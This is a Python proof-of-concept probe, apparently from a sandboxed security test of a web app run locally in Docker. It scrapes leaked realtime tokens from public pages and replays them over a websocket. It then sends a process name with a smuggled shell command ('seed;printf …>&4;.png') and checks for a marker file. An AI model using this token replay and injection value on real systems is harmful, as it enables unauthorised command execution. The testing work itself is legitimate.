#!/usr/bin/env python3
from __future__ import annotations

import base64
import contextlib
import html
import json
import os
from pathlib import Path
import re
import signal
import socket
import subprocess
import time
import urllib.error
import urllib.request

import unauth_ws_surface_probe as uws


ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "public_realtime_token_probe"
NONCE = f"pubtok{os.getpid()}"
PROCESS_NAME = f"seed;printf {NONCE}>&4;.png"
TOKEN_RE = re.compile(r"(?<![A-Za-z0-9_-])([A-Za-z0-9_-]{12,}={0,2}\.[0-9a-fA-F]{80})(?![0-9a-fA-F])")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        return None


def configure_stack_harness() -> None:
    uws.OUT = OUT
    uws.RUNTIME = OUT / "runtime"
    uws.SOCK = OUT / "sock" / "whws.sock"
    uws.NAME = f"whcms-codex09-pubtok-{os.getpid()}"
    uws.PROCESS_NAME = PROCESS_NAME


def fetch(base: str, path: str) -> dict:
    req = urllib.request.Request(base + path, headers={"User-Agent": "codex-public-token-probe"})
    opener = urllib.request.build_opener(NoRedirect)
    try:
        resp = opener.open(req, timeout=5)
    except urllib.error.HTTPError as err:
        resp = err
    body = resp.read()
    text = body.decode("utf-8", "replace")
    return {
        "path": path,
        "status": getattr(resp, "code", None),
        "location": resp.headers.get("Location"),
        "content_type": resp.headers.get("Content-Type"),
        "set_cookie": resp.headers.get("Set-Cookie"),
        "body_len": len(body),
        "body_sample": text[:1200],
        "body": text,
    }


def wait_http(port: int) -> None:
    deadline = time.time() + 30
    base = f"http://127.0.0.1:{port}"
    last = None
    while time.time() < deadline:
        try:
            got = fetch(base, "/")
            if got["status"] == 200:
                return
        except Exception as exc:
            last = repr(exc)
        time.sleep(0.25)
    raise RuntimeError(f"HTTP never became ready: {last}")


def b64_decode_payload(s: str) -> str:
    raw = s.split(".", 1)[0]
    padded = raw + "=" * ((4 - len(raw) % 4) % 4)
    for decoder in (base64.urlsafe_b64decode, base64.b64decode):
        try:
            return decoder(padded.encode()).decode("utf-8", "replace")
        except Exception:
            continue
    return ""


def html_token_context(text: str, token: str) -> str:
    idx = text.find(token)
    if idx < 0:
        return ""
    lo = max(0, idx - 180)
    hi = min(len(text), idx + len(token) + 180)
    return html.unescape(text[lo:hi])


def extract_tokens(pages: list[dict]) -> list[dict]:
    seen = {}
    for page in pages:
        text = page.get("body", "")
        for match in TOKEN_RE.finditer(text):
            token = match.group(1)
            if token in seen:
                seen[token]["paths"].append(page["path"])
                continue
            seen[token] = {
                "token": token,
                "paths": [page["path"]],
                "payload": b64_decode_payload(token),
                "context": html_token_context(text, token),
            }
    return list(seen.values())


def ws_with_token(port: int, token: str, label: str) -> dict:
    frames = [
        json.dumps({"type": "auth", "token": token}, separators=(",", ":")),
        json.dumps({"type": "process", "name": PROCESS_NAME}, separators=(",", ":")),
    ]
    return uws.web_ws_case(port, label, "/ws", frames)


def upload_tree() -> list[str]:
    base = OUT / "runtime" / "uploads"
    if not base.exists():
        return []
    return sorted(str(p.relative_to(base)) for p in base.rglob("*"))


def main() -> int:
    configure_stack_harness()
    uws.reset_runtime()
    port = uws.free_port()
    proc: subprocess.Popen[bytes] | None = None
    report: dict = {"nonce": NONCE, "process_name": PROCESS_NAME, "pages": [], "tokens": [], "ws_cases": []}
    try:
        proc = uws.start_stack(port)
        wait_http(port)
        base = f"http://127.0.0.1:{port}"
        paths = [
            "/",
            "/post/1",
            "/post/2",
            "/login",
            "/dashboard",
            "/assets/realtime.js",
        ]
        report["pages"] = [fetch(base, path) for path in paths]
        report["tokens"] = extract_tokens(report["pages"])
        for idx, rec in enumerate(report["tokens"]):
            report["ws_cases"].append(ws_with_token(port, rec["token"], f"token_{idx}"))
        time.sleep(0.5)
        report["upload_tree"] = upload_tree()
        report["marker_paths"] = [p for p in report["upload_tree"] if NONCE in p]
        for name in ["inner.stdout", "inner.stderr", "web.stdout", "web.stderr", "signer.stdout", "signer.stderr"]:
            p = OUT / name
            report[name] = p.read_text(errors="replace")[-5000:] if p.exists() else ""
    finally:
        uws.run(["docker", "rm", "-f", uws.NAME])
        if proc and proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                proc.kill()
    payloads = []
    for case in report["ws_cases"]:
        for frame in case.get("frames", []):
            payloads.append(frame.get("payload", ""))
    summary = {
        "nonce": NONCE,
        "page_statuses": {p["path"]: p["status"] for p in report["pages"]},
        "token_count": len(report["tokens"]),
        "tokens": [{"paths": t["paths"], "payload": t["payload"], "context": t["context"][:220]} for t in report["tokens"]],
        "ws_payloads": payloads,
        "has_auth_ok": any('"auth","ok":true' in p for p in payloads),
        "has_process_ok": any('"process","ok":true' in p for p in payloads),
        "marker_paths": report.get("marker_paths", []),
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
